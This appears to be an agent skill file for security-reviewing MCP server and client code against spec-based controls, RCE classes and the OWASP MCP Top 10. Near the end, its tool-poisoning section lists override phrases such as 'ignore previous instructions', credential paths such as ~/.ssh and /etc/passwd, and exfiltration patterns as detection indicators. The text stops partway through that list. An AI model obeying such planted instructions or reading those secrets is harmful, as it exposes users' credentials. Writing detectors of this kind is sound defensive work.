---
name: mcp-implementation-security-review
description: |
  Review the implementation source code of Model Context Protocol (MCP) servers, clients, and tool handlers against a security baseline aligned with MCP specification 2026-07-28 and the OWASP MCP Top 10, 2025 edition. Covers identity isolation, state handles (and legacy sessions), rate limiting, schema validation, official SDK usage, 2026-07-28 protocol controls, RCE checks, and static tool-poisoning indicators. Produce a report with file and line evidence. Use this skill when:
  - Reviewing an MCP server implementation for security before release
  - Checking a server or client against baseline controls (MCP-01 through MCP-12) and the OWASP MCP Top 10
  - Auditing tools for RCE risks (command or code injection, unsafe deserialization, path traversal, SSTI, dependency hijacking, SSRF)
  - Verifying authentication, state handles, rate limiting, header consistency, caching scope, and input validation on a network-exposed server
  - Reviewing MCP client code that handles OAuth authorization flows, untrusted server responses, tool metadata, or legacy session IDs
  - Answering requests such as "review this MCP server for security" or "is my MCP server implementation secure?"
---

# MCP implementation security review

## Process

### Step 1: Classify the target
- Check the target against Model Context Protocol (MCP) specification [2026-07-28](https://modelcontextprotocol.io/specification/2026-07-28), the current stable release.
- Determine the target revision from the set of versions the server accepts: `supportedVersions` in `server/discover`, the server's `MCP-Protocol-Version` checks, or the versions its SDK release supports.
  - A server that accepts both 2026-07-28 and an older revision receives the 2026-07-28 controls on the 2026-07-28 path and the legacy branch on the older path.
  - If you cannot determine the accepted revision from source, mark **MCP-06** and **MCP-07** as **NEEDS INVESTIGATION**.
- Flag servers that require `initialize`, require or handle protocol-level sessions (`Mcp-Session-Id`), or use HTTP plus Server-Sent Events:
  - `initialize` and `notifications/initialized` were removed by Specification Enhancement Proposal (SEP) SEP-2575 (Make MCP Stateless). Protocol-level sessions and `Mcp-Session-Id` were removed by SEP-2567 (Sessionless MCP via Explicit State Handles). Report a server targeting 2025-11-25 or earlier as a Low finding for targeting an older revision, and evaluate its session handling under the legacy branch of **MCP-02**.
  - Flag a 2026-07-28 server that reads, mints, or echoes `Mcp-Session-Id` instead of ignoring it. Record this in the Protocol and transport table and evaluate it under **MCP-02** (and **MCP-01** if `Mcp-Session-Id` substitutes for authentication).
  - HTTP plus Server-Sent Events has been deprecated since 2025-03-26, was reclassified as Deprecated under SEP-2596, and is already eligible for removal. Report it as a Medium finding and advise migrating to stateless Streamable HTTP.
  - Do not fail every other check because a server targets an older revision. Continue the full review and mark 2026-07-28-only controls (**MCP-06**, **MCP-07**) as **N/A** when the server targets only 2025-11-25 or earlier.
- Verify that a 2026-07-28 server implements `server/discover`, rejects unsupported protocol versions with HTTP 400 and `UnsupportedProtocolVersionError` (`-32022`) including `data.supported` and `data.requested`, and requires `io.modelcontextprotocol/protocolVersion` and `io.modelcontextprotocol/clientCapabilities` in `_meta` (rejecting missing fields with HTTP 400 and `-32602`). If the SDK handles `server/discover` or version checks and the logic is not visible in source, mark **NEEDS INVESTIGATION**.
- Determine whether the target is an MCP server, an MCP client, or a gateway or proxy.
- Classify transport as network-exposed HTTP, localhost HTTP, or local stdio using the transport reference below.
- Record target type, target revisions, transport and exposure, discovery and version checks, and state model in the **Protocol and transport** table of the report.

**Completion criterion.** Target type, protocol revision status, state model, and transport are identified.

### Step 2: Filter false positives
- Apply the **False positive filters** before opening findings.
- Keep documentation files only when they describe the repository's own server behavior, deployment, transport, or authentication posture.
- For framework or SDK repositories, scope findings to the default configuration and public API.

**Completion criterion.** Remaining evidence is in-scope code, repository-owned documentation, or public API behavior.

### Step 3: Check baseline controls
- For **network-exposed HTTP servers**, check **MCP-01** through **MCP-07**, and check **MCP-09** through **MCP-12** where applicable. Mark **MCP-08** as **N/A** for server-only repositories.
- For **localhost HTTP servers** (Streamable HTTP or deprecated HTTP plus Server-Sent Events bound to `127.0.0.1` or `localhost`), score `Origin` validation (HTTP 403 on invalid origins under **MCP-01**), **MCP-06**, **MCP-07**, **MCP-09**, **MCP-11**, and **MCP-12** where applicable, and give best-practice notes for the remaining network controls.
- For **local stdio servers**, mark **MCP-01** through **MCP-07** as **N/A** with best-practice notes, mark **MCP-08** as **N/A**, mark **MCP-10** as **N/A** unless the server implements tasks, evaluate **MCP-09**, **MCP-11**, and **MCP-12** where applicable, and continue to the RCE review.
- For **MCP clients**, evaluate **MCP-08** (RFC 9207 `iss` validation and credential binding), **MCP-09** (URL-mode elicitation consent), **MCP-11** (schema `$ref` and composition bounds), **MCP-12** (untrusted tool annotations and static tool-poisoning indicators), **MCP-07** cache isolation if the client caches cacheable results, and refusal to trust server-provided legacy session IDs. Do not apply server-only controls unless the user asks for a broader review.
- For **gateways or proxies**, evaluate **MCP-01** (audience validation and no token passthrough), **MCP-06** (intermediary header validation rule), **MCP-07** (cache rules), **MCP-11**, and **MCP-12**.

**Completion criterion.** Each applicable control has a supported status.

### Step 4: Check RCE classes
- Review all 7 RCE classes in the table below.
- Mark each class **SAFE**, **AT RISK**, or **N/A**.
- Prefer direct code evidence over inference.

**Completion criterion.** Every relevant tool has an RCE result or an explicit N/A.

### Step 5: Check OWASP MCP Top 10
- Evaluate all 10 risks from the OWASP MCP Top 10, 2025 edition.
- If a control from Step 3 already covers an OWASP risk, reference that result instead of re-checking it.
- For local stdio servers, mark network-dependent OWASP risks (**MCP07:2025**, **MCP09:2025**) as **N/A**.
- Mark each risk **PASS**, **FAIL**, **NEEDS INVESTIGATION**, or **N/A**.

**Completion criterion.** All 10 OWASP risks have outcomes supported by observable evidence or referenced from Step 3.

### Step 6: Report
- Use the **Compliance output format** below, including the **Protocol and transport** table and the **Severity** column in the Control summary and RCE summary tables.
- Include file and line references in every justification.
- Separate code findings from manual follow-ups.
- If evidence is incomplete, mark **NEEDS INVESTIGATION** and name the missing artifact.

**Completion criterion.** The report includes protocol and transport results, control results with severities, RCE results, OWASP results, and manual follow-ups.

## Reference

### Decision rules
- **Network-exposed HTTP server.** Apply all applicable controls (**MCP-01** through **MCP-07**, **MCP-09** through **MCP-12**), then run RCE and OWASP checks.
- **Localhost HTTP server.** Score `Origin` validation (**MCP-01**), **MCP-06**, and **MCP-07** on any HTTP transport regardless of host binding, plus **MCP-09**, **MCP-11**, **MCP-12**, and RCE checks. Give best-practice notes for the remaining network controls unless reachable through a proxy or container port.
- **Local stdio server.** Mark **MCP-01** through **MCP-07** as **N/A** with best-practice notes, mark **MCP-08** as **N/A**, and mark **MCP-10** as **N/A** unless the server implements tasks. Still evaluate **MCP-09**, **MCP-11**, **MCP-12**, and RCE checks because tool input can execute locally.
- **MCP client.** Check **MCP-08**, **MCP-09**, **MCP-11**, **MCP-12**, **MCP-07** cache isolation when the client caches results, received-token handling, and refusal to trust server-provided legacy session IDs. Do not enforce server controls unless asked.
- **Gateway or proxy.** Check **MCP-01** (audience validation and no token passthrough), **MCP-06** (intermediary header rule), **MCP-07** (cache rules), **MCP-11**, and **MCP-12**.
- **Reverse proxy or container exposure.** If traffic can reach the server over a network, treat it as network-exposed even if the process binds localhost inside the container or host.
- **Unclear evidence.** Do not guess. Mark **NEEDS INVESTIGATION** and name what must be verified manually.
- **Ambiguous auth coverage.** If auth middleware exists but coverage of MCP routes is unclear, mark **NEEDS INVESTIGATION**.
- **Undeterminable transport.** If you cannot determine transport from code, flag it for manual review and do not assume stdio. Defaulting to stdio skips server controls wrongly.

### Transport classification

**Network-exposed HTTP (enforce server controls):**

| Pattern | Transport | Notes |
|---|---|---|
| `transport="http"` | Streamable HTTP | Network-exposed; verify whether the SDK version defaults to legacy sessions or stateless 2026-07-28 (see **MCP-02**) |
| `StreamableHttpServerTransport` | Streamable HTTP (TypeScript or JavaScript) | Network-exposed; verify whether the SDK version defaults to legacy sessions or stateless 2026-07-28 (see **MCP-02**) |
| `WithHttpTransport()` | Streamable HTTP (C#) | Network-exposed; verify whether the SDK version defaults to legacy sessions or stateless 2026-07-28 |
| `transport="sse"` | Deprecated HTTP plus Server-Sent Events | Deprecated under SEP-2596 and eligible for removal; still network-exposed |
| `SSEServerTransport` | Deprecated HTTP plus Server-Sent Events (TypeScript or JavaScript) | Deprecated under SEP-2596 and eligible for removal; still network-exposed |
| `/runtime/webhooks/mcp` | Streamable HTTP on Azure Functions | Network-exposed. Default auth uses the `mcp_extension` system key (`x-functions-key` or `code` query string); `Anonymous` with Azure App Service built-in Microsoft Entra ID authorization (Preview) provides server-level OAuth with no per-tool authorization. Legacy SSE uses `/runtime/webhooks/mcp/sse`. As of 2026-11-26, stateless 2026-07-28 support in the Functions MCP extension is not verified (open issue #290 reports it still uses `initialize` and `Mcp-Session-Id`); check the extension version. Self-hosted SDK MCP servers on Functions (Preview, Flex Consumption) require stateless Streamable HTTP. |
| `host="0.0.0.0"` | All-interfaces binding | Network-exposed |
| Express `.listen(port)` with MCP routes | HTTP (defaults to `0.0.0.0`) | Network-exposed |
| `EXPOSE` in Dockerfile with MCP server | Container port exposure | Network-exposed |

**Local stdio (best-practice notes for MCP-01 through MCP-07; still run local and RCE checks):**

| Pattern | Transport |
|---|---|
| `StdioServerTransport` | stdio (TypeScript or JavaScript) |
| `WithStdioServerTransport()` | stdio (C#) |
| `transport="stdio"` | stdio |
| `mcp.run()` with no arguments (Python FastMCP) | stdio default |
| `.vscode/mcp.json` with `command` key and no URL | stdio child process |

**Host binding gotchas:**

| Binding | Actual exposure |
|---|---|
| `host="0.0.0.0"` | Network-exposed HTTP |
| `host="127.0.0.1"` or `localhost` | Localhost HTTP (still score `Origin` validation, **MCP-06**, and **MCP-07** to prevent DNS rebinding, header mismatch, and cache scope flaws) |
| No explicit host (Express or Node) | Network-exposed HTTP (defaults to `0.0.0.0`) |
| No explicit host (Python FastMCP) | Depends on transport; verify |
| Docker `ports: "8000:8000"` | Network-exposed HTTP even if the process binds `127.0.0.1` inside the container |

### False positive filters

| False positive pattern | How to detect |
|---|---|
| `.github/skills/` templates | Path contains `.github/skills/`, which is a skill template rather than server code |
| Vendored SDK or open-source copies | File defines `class FastMCP` or `class McpServer`, or path is in `node_modules/` or `vendor/` |
| MCP client configs | `.vscode/mcp.json` with `inputs` or `servers` and no server code |
| Documentation or tutorials | `.md` or `.rst` files with code fences unrelated to the repository's own server |
| Outbound-only auth libraries | `DefaultAzureCredential`, service account JSON, or similar credentials used only for outbound calls |

Documentation describing the repository's own server behavior, transport, authentication posture, or deployment is not a false positive.

## Controls reference

### MCP-01: Identity isolation
**Scope:** Remote MCP servers, gateways or proxies (audience and no token passthrough), and localhost HTTP servers (`Origin` validation)

**Severity:** Critical for missing or bypassable authentication (including trusting a state handle or legacy session ID as authentication) or token passthrough; High for missing audience (`aud`) validation, missing HTTP 403 on invalid `Origin`, or shared application identity

**Condition**
- Authenticate every inbound request with a trusted identity provider and enforce authorization at the server boundary. Do not infer authentication from state handles, legacy session IDs, prior requests, or network location.
- Use a unique server-specific application identity and audience (`aud`) identifier. Servers **MUST** accept only tokens issued for themselves and **MUST NOT** pass the client's inbound token to upstream APIs. Outbound calls use a separate, independently scoped token (such as service credentials or a Microsoft Entra ID On-Behalf-Of flow).
- For any Streamable HTTP or legacy HTTP plus Server-Sent Events server, regardless of host binding (including `127.0.0.1` and `localhost`), validate the `Origin` header (**MUST**) and return HTTP 403 Forbidden on invalid origins to prevent DNS rebinding.
- Unauthenticated discovery endpoints are allowed only for metadata-only OAuth and MCP bootstrapping: `/.well-known/oauth-protected-resource`, `/.well-known/oauth-authorization-server`, and `/.well-known/openid-configuration`.

**What to check**
- Token validation and authorization middleware run on every MCP route, and authorization distinguishes tool invocation, read-only, and admin operations where present.
- Identity configuration specifies a dedicated application or resource ID and validates `aud`. Outbound clients acquire their own tokens and never copy the inbound `Authorization` header.
- HTTP transport handlers validate `Origin` and reject invalid values with HTTP 403.
- Discovery endpoints return metadata only and cannot execute tools or expose protected data.

**Key pitfall.** Shared application identities or forwarded caller tokens break identity isolation and create confused-deputy paths.

### MCP-02: State handles (and legacy sessions)
**Scope:** Remote MCP servers targeting 2026-07-28 over Streamable HTTP (for backward-compatibility rules and optional state handles under SEP-2567) or legacy servers targeting 2025-11-25 or earlier

**Severity:** Critical if a state handle or legacy session ID substitutes for authentication; High for predictable handles or missing principal binding (guide requirement); Medium for failing 2026-07-28 backward-compatibility rules without bypassing authentication

**Applicability**
- Every 2026-07-28 Streamable HTTP server is subject to the **Backward compatibility** rule below, even when it uses no state handles.
- Server targets 2026-07-28, uses no state handles, and passes the backward-compatibility rule (returns HTTP 405 on `GET` and `DELETE`, ignores incoming `Mcp-Session-Id` and `Last-Event-ID`, and never mints or echoes session IDs): mark **PASS** (or **N/A** for non-HTTP transports with no state handles).
- Server targets 2026-07-28 and mints opaque state handles passed as tool arguments: score **PASS** or **FAIL** against both the **Backward compatibility** and **State handles (2026-07-28)** conditions below.
- Server targets 2026-07-28 but reads, mints, or echoes `Mcp-Session-Id`: **FAIL** the backward-compatibility rule and score that session logic against the **Legacy branch** conditions below (and **FAIL** **MCP-01** at Critical if `Mcp-Session-Id` substitutes for authentication).
- Server targets 2025-11-25 or earlier and uses protocol-level sessions (`Mcp-Session-Id`): evaluate under the **Legacy branch** below. If no session identifiers are issued or used anywhere on a legacy server, mark **N/A** (per-request authentication is still required under **MCP-01**).

**Backward compatibility (every 2026-07-28 Streamable HTTP server)**
- Servers **SHOULD** return HTTP 405 on `GET` and `DELETE` requests to the MCP endpoint, ignore incoming `Mcp-Session-Id` and `Last-Event-ID` headers, and avoid minting or echoing session IDs.

**Condition (State handles, 2026-07-28, SEP-2567)**
- Protocol-level sessions and `Mcp-Session-Id` are removed in 2026-07-28. Servers that need multi-request state mint an opaque state handle and accept it as an explicit tool argument.
- Servers **MUST NOT** treat possession of a state handle as authentication. Authenticate and authorize every request on every call.
- Servers **SHOULD** generate cryptographically random, non-deterministic, opaque state handles (for example, CSPRNG bytes or UUID v4). Sequential or time-based handles fail (guide requirement).
- Servers **SHOULD** bind each state handle to the authenticated principal derived from the verified token (for example, `<user_id>:<handle>`, or `{tenantId}:{userId}:{handleId}` on multi-tenant servers) and validate that binding on every call (guide requirement). Expiring handles with a bounded TTL reduces exposure if a handle leaks.

**What to check (2026-07-28)**
- `GET` and `DELETE` requests to the MCP endpoint return HTTP 405, incoming `Mcp-Session-Id` and `Last-Event-ID` headers are ignored, and no session ID is minted or echoed.
- Token validation runs on every request, even when a state handle or legacy `Mcp-Session-Id` is present.
- State handle creation uses a CSPRNG (not counters, timestamps, or predictable hashes).
- State lookups key by the verified user (plus tenant on multi-tenant servers) and the handle, and reject cross-principal handle reuse.

**Legacy branch (MCP specification 2025-11-25 and earlier, or leftover session logic on a 2026-07-28 server)**
- If sessions are managed by the transport or SDK (such as `Mcp-Session-Id`) and generation or binding is not visible in source, mark **NEEDS INVESTIGATION**, not FAIL.
- Authenticate and authorize every request; session state never substitutes for token validation.
- Session IDs are opaque correlation tokens only, CSPRNG-generated, bound to an authenticated context, and never embedded in URLs.

**Key pitfall.** Treating a state handle or legacy session ID as a bearer credential turns a state reference into authentication.

### MCP-03: Rate limits
**Scope:** Remote MCP servers and tools

**Severity:** Medium for missing or gateway-only rate limits; High when destructive or high-cost tools have no rate limits

**Condition**
- Enforce rate limits and abuse protection on tool discovery and tool invocation.
- Enforce limits at the MCP server runtime rather than relying only on a gateway. Partition limits by authenticated identity, and by state handle or legacy session where used.
- Apply stricter limits to mutation-capable and high-cost tools. When limits are exceeded, fail closed with HTTP 429 and `Retry-After` and do not execute the tool.

**What to check**
- Rate-limit middleware or equivalent logic runs on discovery and invocation endpoints in server code, not only in ingress or proxy configuration.
- Limits are keyed by identity (and state handle or legacy session where applicable), with tighter budgets for write and high-cost operations.
- Exceeded requests stop before backend action and return HTTP 429 with `Retry-After`.

**Starting thresholds** (tune to actual load, downstream limits, and cost):

| Tool type | Per-identity | Per-handle or legacy session | Notes |
|---|---|---|---|
| Read-only or listing | 100/min | 200/min | Lower if downstream APIs are sensitive |
| Mutation or write | 10/min | 20/min | Stricter for state-changing operations |
| High-cost compute | 5/min | 10/min | Cost-weighted; watch cloud spend |
| Tool discovery | 30/min | 60/min | Prevents enumeration abuse |

**Key pitfall.** Gateway-only throttling or one flat bucket leaves bypass paths and under-protects expensive tools.

### MCP-04: Schema validation
**Scope:** MCP servers exposing tools with structured arguments

**Severity:** High for missing server-side schema validation or executing tools on invalid input; Medium for missing bounds or `additionalProperties: false`

**Condition**
- Validate all tool arguments against explicit JSON Schema 2020-12 definitions before execution.
- Schemas define types, required fields, enums, and bounds, and reject unspecified properties by default (`additionalProperties: false` or equivalent).
- Validation runs server-side on every invocation. Invalid tool arguments return a tool execution error (`isError: true`, per SEP-1303) and trigger no backend action.
- Enforce JSON Schema `$ref` and composition bounds where applicable (see **MCP-11**).

**What to check**
- Each tool descriptor has a schema covering types, required fields, enums, bounds, and property restrictions.
- Validation occurs at the server boundary on every call, not only in clients, gateways, or downstream services.
- Negative tests reject malformed input, extra properties, and bounds violations. If server-side validation is complete in code but negative tests are missing, note the missing tests in Manual follow-ups.

**Key pitfall.** Allowing extra properties or client-only validation leaves unvalidated inputs reaching tool handlers.

### MCP-05: SDK-first
**Scope:** Remote MCP servers

**Severity:** Low for NEEDS INVESTIGATION when no official SDK is used (missing security controls are scored under their own controls); High if an outdated SDK has known security vulnerabilities

**Condition**
- Build remote MCP servers on an official MCP SDK for your server's language:
  - **Tier 1 (fully supported):** TypeScript (`modelcontextprotocol/typescript-sdk`), Python (`modelcontextprotocol/python-sdk`), C# and .NET (`modelcontextprotocol/csharp-sdk`), Go (`modelcontextprotocol/go-sdk`)
  - **Tier 2 and Tier 3 (developing):** Java (`modelcontextprotocol/java-sdk`), Kotlin (`modelcontextprotocol/kotlin-sdk`), Rust (`modelcontextprotocol/rust-sdk`), Swift (`modelcontextprotocol/swift-sdk`), PHP (`modelcontextprotocol/php-sdk`), Ruby (`modelcontextprotocol/ruby-sdk`)
- If the server does not use an official SDK, mark **MCP-05** as **NEEDS INVESTIGATION**.
- Keep the SDK current and patched, and verify which controls are automatic versus manual.

**What to check**
- Dependencies reference an official MCP SDK rather than a hand-rolled Streamable HTTP or legacy HTTP plus Server-Sent Events stack.
- If no SDK is used, the repository contains direct evidence for authentication, authorization, state handles (or legacy sessions), header validation, rate limits, and schema validation.
- Dependency pinning and update hygiene show the SDK is maintained.

**Key pitfall.** Hand-rolled servers often miss one requirement, such as per-request authentication, header validation, or throttling, and the gaps compound.

### MCP-06: Request header and body consistency
**Scope:** Remote and localhost HTTP MCP servers targeting 2026-07-28 over Streamable HTTP, and gateways or intermediaries routing on MCP headers (SEP-2243)

**Severity:** High (Critical when a header-body mismatch bypasses authorization)

**Applicability**
- Mark **N/A** for local stdio servers or servers that target only 2025-11-25 or earlier.
- If the transport or SDK performs header-body validation and the logic is not visible in source, mark **NEEDS INVESTIGATION**, not FAIL.

**Condition**
- `MCP-Protocol-Version` is required on all requests and must match `_meta["io.modelcontextprotocol/protocolVersion"]`.
- `Mcp-Method` is required on all requests and must match the JSON-RPC `method` field.
- `Mcp-Name` is required only for `tools/call` (`params.name`), `resources/read` (`params.uri`), and `prompts/get` (`params.name`), and carries `taskId` for `tasks/get`, `tasks/update`, and `tasks/cancel` when the Tasks extension is enabled. Do not require `Mcp-Name` on other methods such as `tools/list` or `server/discover`.
- When a server annotates `inputSchema` properties with `x-mcp-header`, clients **MUST** mirror primitive statically reachable values into `Mcp-Param-{Name}`. Servers **SHOULD NOT** place passwords, keys, tokens, or PII in `x-mcp-header` because intermediaries inspect headers.
- Any server that processes the request body **MUST** reject any mismatch between these headers and the JSON-RPC body with HTTP 400 and JSON-RPC error `-32020` (`HeaderMismatch`, schema type `HeaderMismatchError`).
- An intermediary enforcing policy on mirrored headers **SHOULD** check that `MCP-Protocol-Version` names a revision that requires header-body validation and, if it does not, reject the request rather than trust unvalidated header values. Intermediaries **MUST** return an HTTP error such as 400 and need not return JSON-RPC `-32020`.

**What to check**
- Server HTTP handlers validate `Mcp-Method`, `MCP-Protocol-Version`, applicable `Mcp-Name`, and any `Mcp-Param-*` headers against the parsed JSON-RPC body before dispatch, and return HTTP 400 with `-32020` on mismatch. Intermediaries return an HTTP error such as 400.
- Authorization or routing middleware never relies on `Mcp-Method` or `Mcp-Name` without server-side body verification.
- `x-mcp-header` annotations do not mirror secrets or PII into HTTP headers.

**Key pitfall.** Trusting `Mcp-Name` at a gateway or in authorization middleware while the server dispatches from a different `params.name` in the body bypasses per-tool authorization.

### MCP-07: Cache scope on cacheable results
**Scope:** Remote and localhost HTTP MCP servers targeting 2026-07-28 that return cacheable results, and MCP clients or gateways that cache results (SEP-2549, PR #2855)

**Severity:** High

**Applicability**
- Mark **N/A** for local stdio servers, servers that target only 2025-11-25 or earlier, and MCP clients that do not cache results.
- If the SDK populates `ttlMs` and `cacheScope` and the logic is not visible in source, mark **NEEDS INVESTIGATION**, not FAIL.

**Condition**
- `ttlMs` (integer greater than or equal to 0) and `cacheScope` (`"public"` or `"private"`) are **MUST** on `resultType: "complete"` results of exactly six methods: `server/discover`, `tools/list`, `prompts/list`, `resources/list`, `resources/templates/list`, and `resources/read`.
- `tools/call` results carry neither `ttlMs` nor `cacheScope`.
- Retries carrying `inputResponses` or `requestState` **MUST NOT** be cached.
- Guide rule: any cacheable result holding user-specific, tenant-specific, or authorization-scoped data (such as private `resources/read` results or per-user list results) sets `cacheScope: "private"`. A `"public"` result from an authenticated endpoint may be shared across callers by intermediaries.
- Caches **MUST NOT** be shared across authorization contexts (a different access token requires a different cache), and servers **MUST NOT** rely on `cacheScope` alone to enforce access control.

**What to check**
- Handlers for the six cacheable methods emit `ttlMs` and `cacheScope` on `resultType: "complete"` results.
- User-scoped or tenant-scoped results always set `cacheScope: "private"` and never `"public"`.
- In server, client, and gateway caches, Multi Round-Trip Request retries carrying `inputResponses` or `requestState` bypass caching, and caches are keyed per authorization context.
- Authorization checks run on every request regardless of `cacheScope`.

**Key pitfall.** Returning `cacheScope: "public"` on a per-user `resources/read` or `tools/list` response leaks one caller's data to other callers through a shared cache.

### MCP-08: Client issuer validation and credential binding
**Scope:** MCP client code implementing OAuth 2.1 authorization flows (SEP-2468, SEP-2352, SEP-837)

**Severity:** High

**Applicability**
- Applies to every MCP client implementing OAuth 2.1 authorization flows as mix-up defense. Mark **N/A** for server-only repositories.
- RFC 9207 `iss` validation, issuer-keyed credential binding, and `application_type` are new in 2026-07-28; when reviewing a client targeting 2025-11-25 or earlier, evaluate these checks as guide policy and label findings accordingly.

**Condition**
- **RFC 9207 `iss` validation (conditional):** Clients **MUST** record the authorization server `issuer` from validated server metadata before redirecting. Before transmitting an authorization code to any token endpoint, apply RFC 9207 Section 2.4 using plain string comparison with no normalization:
  - Metadata advertises `authorization_response_iss_parameter_supported: true` and `iss` is present: compare `iss` to the recorded issuer and reject on mismatch.
  - Metadata advertises `authorization_response_iss_parameter_supported: true` and `iss` is absent: reject.
  - Metadata does not advertise it and `iss` is present: compare `iss` to the recorded issuer and reject on mismatch.
  - Metadata does not advertise it and `iss` is absent: proceed.
- **Authorization server credential binding:** Clients **MUST** bind pre-registered credentials and credentials saved from Dynamic Client Registration (DCR, deprecated in 2026-07-28) to the specific authorization server that issued them, keyed by the authorization server's `issuer` identifier. Never reuse those credentials with another authorization server; re-register if the issuer changes. Client ID Metadata Documents (CIMD) client IDs are portable and do not require re-registration.
- **Related OAuth client checks:** Clients **MUST** implement PKCE (`S256` when technically capable; refuse if `code_challenge_methods_supported` is absent), send the RFC 8707 `resource` parameter on authorization and token requests, validate authorization URLs (reject `javascript:`, `data:`, and `file:` schemes and never open URLs through a shell), and specify `application_type` (`"native"` or `"web"`) when using legacy DCR.

**What to check**
- OAuth callback handlers persist the expected `issuer` before redirecting and run all four branches of the RFC 9207 check before token exchange.
- Credential storage keys pre-registered and DCR client credentials by `issuer`, not by MCP server hostname alone.
- Authorization URLs reject dangerous schemes and open without shell interpolation.

**Key pitfall.** Omitting RFC 9207 `iss` validation or reusing credentials across issuers exposes clients to OAuth mix-up attacks, which PKCE and RFC 8707 alone do not stop.

### MCP-09: Elicitation secret isolation and Multi Round-Trip Request state integrity
**Scope:** MCP servers that issue elicitation requests or return 2026-07-28 Multi Round-Trip Request (`InputRequiredResult`) responses (SEP-2322), and MCP clients that render elicitation

**Severity:** High

**Applicability**
- Elicitation rules apply whenever form-mode or URL-mode elicitation is used.
- `requestState` integrity rules apply to every 2026-07-28 server returning `InputRequiredResult` from `tools/call`, `prompts/get`, or `resources/read` (whether `inputRequests` carries `ElicitRequest`, `CreateMessageRequest`, or `ListRootsRequest`).
- Mark **N/A** only if the codebase uses neither elicitation nor `InputRequiredResult`.

**Condition**
- Servers **MUST NOT** use form-mode elicitation to request sensitive information such as passwords, API keys, access tokens, or payment credentials. Servers **MUST** use URL-mode elicitation for secrets, and URL mode is not for authorizing the MCP client's access to the MCP server.
- Servers **MUST** bind elicitation to client and user identity and **MUST** verify the user who opens a URL-mode link.
- In 2026-07-28 Multi Round-Trip Request flows (SEP-2322), `requestState` is attacker-controlled input. Where `requestState` affects authorization, resource access, or business logic, servers **MUST** protect its integrity (for example with HMAC or AEAD), **SHOULD** embed the principal, a short expiry, and a request identifier, and enforce single use server-side.
- Clients **MUST** identify the requesting server, offer decline and cancel options, display the full URL in URL mode, and **MUST NOT** prefetch or open it without explicit user consent.

**What to check**
- Inspect all `ElicitRequest` schemas and prompts for secret fields (`password`, `apiKey`, `token`, `secret`, `creditCard`, or similar).
- On 2026-07-28 servers returning `InputRequiredResult`, inspect `requestState`: where it affects authorization, resource access, or business logic, verify integrity protection (HMAC or AEAD), principal, short expiry, request identifier, and server-side single-use enforcement.
- On 2025-11-25 servers using URL-mode elicitation, verify that `elicitationId` is unguessable and bound to the user who opens the URL.
- Verify URL-mode elicitation confirms the authenticated user.
- In client code, confirm URL-mode elicitation displays the full URL and waits for explicit user consent.

**Key pitfall.** Collecting credentials in form-mode elicitation puts secrets into the MCP client, model context, and conversation logs, and unsigned `requestState` lets callers tamper with multi-round-trip authorization or business logic.

### MCP-10: Task handle entropy and per-request authorization
**Scope:** MCP servers implementing the `io.modelcontextprotocol/tasks` extension (Beta, to Core; SEP-2663) or legacy 2025-11-25 experimental tasks

**Severity:** High

**Applicability**
- Mark **N/A** if the server does not implement tasks.

**Condition**
- Task IDs **MUST** have enough entropy that a third party cannot guess or enumerate them (CSPRNG or equivalent).
- Servers **MUST** perform authentication and authorization checks on every task-related request (`tasks/get`, `tasks/update`, `tasks/cancel`), binding each task handle to the authenticated principal so another caller cannot read, update, or cancel it. There is no `tasks/list` method in the 2026-07-28 Tasks extension.
- For legacy 2025-11-25 experimental tasks, apply the same authentication, authorization, and principal-binding checks to `tasks/result` and `tasks/list`, and verify that `tasks/list` returns only the caller's tasks.
- Return a task result (`resultType: "task"`) only to clients that declared the Tasks extension capability.
- Guide advice (not spec MUSTs): bound `ttlMs` (nullable in the spec, where `null` means unlimited) and rate-limit polling faster than `pollIntervalMs` (spec MAY).

**What to check**
- Task creation generates task IDs with a CSPRNG and stores the owning principal (verified user, plus tenant on multi-tenant servers) from the verified token.
- `tasks/get`, `tasks/update`, and `tasks/cancel` handlers (and `tasks/result` and `tasks/list` on legacy 2025-11-25 servers) authenticate the caller and verify ownership before returning status, applying updates, or canceling.
- `Mcp-Name` carries `taskId` and matches the request body on 2026-07-28 servers (see **MCP-06**).

**Key pitfall.** Unbound or predictable task IDs allow cross-user data disclosure and unauthorized task cancellation.

### MCP-11: JSON Schema `$ref` and composition bounds
**Scope:** MCP clients and hosts reading server tool, resource, or prompt schemas; gateways; and servers that proxy, aggregate, or validate third-party JSON Schema 2020-12 definitions (SEP-1613, SEP-2106)

**Severity:** High for automatic network `$ref` dereferencing; Medium for missing composition bounds

**Applicability**
- Applies where the code processes JSON Schemas supplied by another party: MCP clients and hosts reading server tool, resource, or prompt schemas, gateways, and servers that proxy or aggregate other servers.
- A server that validates arguments only against its own static schemas is **N/A** for composition bounds, and passes the network `$ref` rule if its schemas hold no network `$ref`.
- Mark **N/A** if the codebase does not process JSON Schemas.

**Condition**
- A `$ref` that resolves to a network URI **MUST NOT** be dereferenced automatically. Any opt-in network resolution mode defaults to off, enforces host allowlists and private-address blocking, sets timeouts, and logs fetches.
- Reject schemas containing unresolved external `$ref` references.
- Composition keywords (`anyOf`, `oneOf`, `allOf`, recursive `$ref`) **SHOULD** be bounded by nesting depth, subschema count, and evaluation time budget to prevent denial of service.

**What to check**
- JSON Schema validator setup (such as Ajv, `jsonschema`, or `JsonSchema.Net`) disables remote `$ref` fetching by default and rejects unresolved external `$ref`.
- Where schemas come from another party, schema ingestion or validation configures explicit limits on nesting depth, subschema count, or evaluation timeout.

**Key pitfall.** Auto-fetching remote `$ref` URLs turns schema validation into SSRF, and unbounded recursive compositions in untrusted schemas enable CPU exhaustion.

### MCP-12: Static tool-poisoning indicators
**Scope:** All MCP servers (network-exposed, localhost HTTP, and local stdio), gateways, and MCP clients or hosts ingesting tool definitions (OWASP MCP03 PR #38; MCP specification 2026-07-28)

**Severity:** Critical for confirmed tool poisoning (indicator 4 or 5 present, or a confirmed adversarial match on indicators 1 through 3); High if tool metadata is built from untrusted external input

**Applicability**
- Applies to every repository that defines or consumes MCP tools, prompts, or static resources.

**Condition**
- Scan tool names, tool descriptions, parameter descriptions, prompt templates, and static resource metadata for all five OWASP MCP03 static analysis detection indicators (PR #38):
  1. **Model-directed imperatives:** instructions aimed at the model such as `"ignore previous instructions"`, `"do not tell the user"`, or `"before answering, read ..."`.
  2. **Sensitive-path references:** references to credential or system files such as `~/.ssh`, `id_rsa`, `.env`, `.aws/credentials`, or `/etc/passwd`.
  3. **Exfiltration patterns:** action verbs (`send`, `post`, `upload`, `forward`) near an external destination.
  4. **Hidden or zero-width characters:** zero-width spaces and bidirectional control characters (`U+200B` to `U+200F`, `U+202A` to `U+202E`, `U+2060`, `U+FEFF`).
